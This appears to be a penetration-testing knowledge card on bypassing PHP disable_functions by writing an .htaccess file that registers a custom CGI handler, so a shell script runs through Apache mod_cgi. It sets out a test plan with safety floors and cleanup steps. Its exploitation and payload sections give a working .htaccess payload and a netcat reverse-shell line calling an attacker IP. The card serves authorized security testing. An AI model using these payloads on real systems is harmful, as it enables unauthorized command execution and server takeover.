# PHP disable_functions Bypass via mod_cgi + .htaccess

`network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-mod_cgi.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/disable_functions-bypass-mod_cgi.md)

> When Apache has mod_cgi and the attacker can write .htaccess plus a file in a web dir, registering a new CGI handler executes that file outside the PHP interpreter, bypassing disable_functions.

## Fire when you see (fingerprints)
- Apache serving PHP with mod_cgi enabled (check in_array('mod_cgi', apache_get_modules()))
- Web-accessible directory is writable (is_writable('.'))
- .htaccess overrides honored (AllowOverride permits Options/AddHandler)
- disable_functions set so normal PHP command execution is blocked
- PHP has file-write primitive (file_put_contents) but no exec


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* you already hold a PHP file-write-into-a-web-dir primitive (webshell `file_put_contents`, upload-to-webroot, archive extraction) and disable_functions blocks exec. *do:* run the card's three-prereq check — `in_array('mod_cgi', apache_get_modules())`, `is_writable('.')`, and the `SetEnv HTACCESS on` + redirect + re-read `$_SERVER['HTACCESS']` probe. *expect:* all three true. *→* pass: P1 · fail (any false): technique aborts, stop.
- [P0.2] controlled host/account; proxy on; baseline: list the target dir and back up any existing `.htaccess` → `.htaccess.bak` BEFORE writing. floor: never clobber a live `.htaccess` without a restore path.

**P1 · Surface mapping**
- [P1.1] enumerate writable web-served dirs you control and confirm `AllowOverride` there permits `Options`/`AddHandler` — `AllowOverride None` makes `.htaccess` inert and kills this path. One line per candidate dir.

**P2 · Detection probes**
- [P2.1] *do:* append `SetEnv HTACCESS on` to `.htaccess`, re-request the script, read back `$_SERVER['HTACCESS']`. *expect:* `HTACCESS` populated → overrides are honored. *→* pass: P3 · fail: AllowOverride None — blocked-by-control, refute.

**P3 · Confirmation**
- [P3.1] *do:* write `.htaccess` (`Options +ExecCGI` + `AddHandler cgi-script .dizzle`) and a `.dizzle` script whose body is a BENIGN marker — CGI header + `id`/`echo <nonce>` (see Payloads) — chmod 777, request the `.dizzle` over HTTP. baseline: a `.dizzle` requested with no handler registered serves as inert text/download. *expect:* response body contains the nonce / `uid=` → file executed via mod_cgi outside the PHP interpreter, disable_functions bypassed. *→* pass: P4. floor: marker only; if `Options +ExecCGI` 500s the dir, restore `.htaccess` from `.bak` immediately.

**P4 · Exploitation ladder**
- [P4.1] read rung: `id; uname -a; hostname` via the CGI script, capture. *expect:* output as the Apache user → OS command exec free of disable_functions. STOP — one benign marker is the proof. floor: no data exfil.
- [P4.2] (reference-only) reverse shell `nc -c '/bin/bash' …` from Payloads: NAME it, do not fire on a live BB target. floor: ⛔ outbound shell/persistence = out-of-floor — operator-approval + controlled host only.

**P5 · Escalation & chaining**
- [P5.1] ceiling = OS command exec as the Apache user; this is the amplifier that upgrades a PHP file-write/upload/LFI-to-write foothold to full RCE — the delivery primitive's reachability sets base severity. If mod_cgi is absent, pivot to sibling disable_functions-bypass cards (php-7.0-7.4 UAF, imagick).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: three-prereq output, baseline dir listing + `.htaccess.bak`, raw reqs writing `.htaccess`/`shell.dizzle`, HTTP req/resp of the `.dizzle` showing the nonce, screenshot/HAR. Run the 8-gate. CLEANUP is part of evidence: restore `.htaccess` from `.bak`, delete `shell.dizzle`, confirm the dir is back to baseline. Severity = demonstrated ceiling (authed RCE amplifier).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "AllowOverride None — blocked") + cleanup confirmation, evidence ref to this card's `## Live results` and engagement memory; refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** requesting the written `.dizzle` over HTTP returns a response body containing the unique nonce / `uid=` from its benign marker — proof the file ran via mod_cgi outside the PHP interpreter, bypassing `disable_functions`. Baseline: the same `.dizzle` with no handler registered is served inert (text/download), no execution.
- **Success shapes:** Apache/Unix `.htaccess` (`Options +ExecCGI` + `AddHandler cgi-script .dizzle`) + a `.dizzle` emitting the CGI header (`Content-Type: text/html\n\n`) then `id`/`echo <nonce>` → `uid=…`/nonce in the HTTP response. The three-prereq gate (`mod_cgi` loaded, dir writable, `$_SERVER['HTACCESS']` populated after `SetEnv HTACCESS on`) passing is the precondition; `AllowOverride None` (no HTACCESS echo) is a true negative, not the signal.
- **Benign proof (floor):** back up any live `.htaccess` → `.htaccess.bak` first; one benign marker only (no reverse shell — that rung is reference-only); CLEANUP is part of proof — restore `.htaccess` from `.bak`, delete `shell.dizzle`, confirm the dir is back to baseline.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — OS command exec as the Apache user free of `disable_functions`; this amplifies a PHP file-write/upload foothold to full RCE, so the delivery primitive's reachability (precondition) sets how it bands, recorded separately.
- **Fallback:** clean deterministic oracle (in-band command output in the CGI response).

**Dedup:** per-input · key = host + writable web-served dir with `.htaccess` overrides (the CGI exec sink) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Append 'SetEnv HTACCESS on' to .htaccess, redirect, and re-check $_SERVER['HTACCESS'] to confirm .htaccess is honored
- Check mod_cgi loaded, directory writable, and htaccess working — all three required
- PoC reports each prerequisite before attempting execution


## Exploitation
- Write .htaccess with 'Options +ExecCGI' and 'AddHandler cgi-script .dizzle' to register a custom CGI extension
- Write a shell script (e.g. shell.dizzle) starting with #!/bin/bash and emitting 'Content-Type: text/html\n\n' CGI header
- chmod the script 777
- Invoke the script via HTTP (e.g. <img src='shell.dizzle'>) so Apache runs it through mod_cgi outside PHP, bypassing disable_functions


## Escalation
- Reverse shell: script runs nc -c '/bin/bash' ATTACKER_IP 4444
- Arbitrary OS command execution as the Apache user, free of PHP's disable_functions


## Bypasses
- disable_functions (code runs as a CGI script, not under the PHP interpreter)


## Payloads
```
Options +ExecCGI\nAddHandler cgi-script .dizzle  (written to .htaccess)
#!/bin/bash\necho -ne "Content-Type: text/html\\n\\n"\nnc -c '/bin/bash' 172.16.15.1 4444  (shell.dizzle)
```


## Tools
- mod_cgi
- Apache .htaccess AddHandler cgi-script
- netcat (nc)


## Notes
- PoC backs up original .htaccess to .htaccess.bak before overwriting
- Requires all three: mod_cgi enabled, writable dir, .htaccess honored — script aborts otherwise


## Related
- PHP disable_functions / open_basedir bypass family
- Apache .htaccess abuse
- Web shell upload
